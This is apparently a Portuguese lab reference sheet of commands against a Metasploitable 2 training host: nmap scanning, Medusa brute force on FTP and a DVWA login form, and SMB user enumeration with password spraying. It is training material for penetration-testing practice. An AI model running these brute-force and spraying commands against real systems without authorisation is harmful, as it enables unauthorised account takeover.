# Guia Rápido de Comandos (Referência)

> **Uso exclusivo em laboratório controlado.** Alvo utilizado: Metasploitable 2 (`192.168.56.101`).

## 1. Rede e Conectividade

```bash
# Testar se o IP está acessível (3 pacotes ICMP)
ping -c 3 192.168.56.101
```

## 2. Reconhecimento com Nmap

```bash
# Descobrir serviços e versões nas portas conhecidas do desafio
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

## 3. Ajuda e Opções dos Módulos do Medusa

```bash
# Listar módulos disponíveis
medusa -d

# Ver parâmetros específicos de um módulo
medusa -M ftp -q
medusa -M web-form -q
medusa -M smbnt -q
```

## 4. Cenário 1 — FTP

```bash
# Confirmar se o serviço FTP responde com tela de login
ftp 192.168.56.101

# Criar as duas wordlists (.txt)
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

# Força bruta em FTP com 6 threads simultâneas
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

# Validação manual com a credencial encontrada (msfadmin / msfadmin)
ftp 192.168.56.101
```

## 5. Cenário 2 — DVWA (Formulário Web)

```bash
# Automação em formulário web (nível Low no DVWA)
medusa -h 192.168.56.101 \
       -u admin \
       -P wordlists/pass.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"get?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect." \
       -m CUSTOM-HEADER:"Cookie: PHPSESSID=<SEU_PHPSESSID>; security=low"
```

## 6. Cenário 3 — SMB (Enumeração e Password Spraying)

```bash
# Enumeração de usuários
enum4linux -U 192.168.56.101

# Listagem de compartilhamentos sem autenticação (teste de exposição)
smbclient -L //192.168.56.101 -N

# Password spraying com lista curta de senhas
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/spray_passwords.txt -M smbnt -t 2

# Validação manual com credencial encontrada
smbclient -L //192.168.56.101 -U <USUARIO_ENCONTRADO>
```
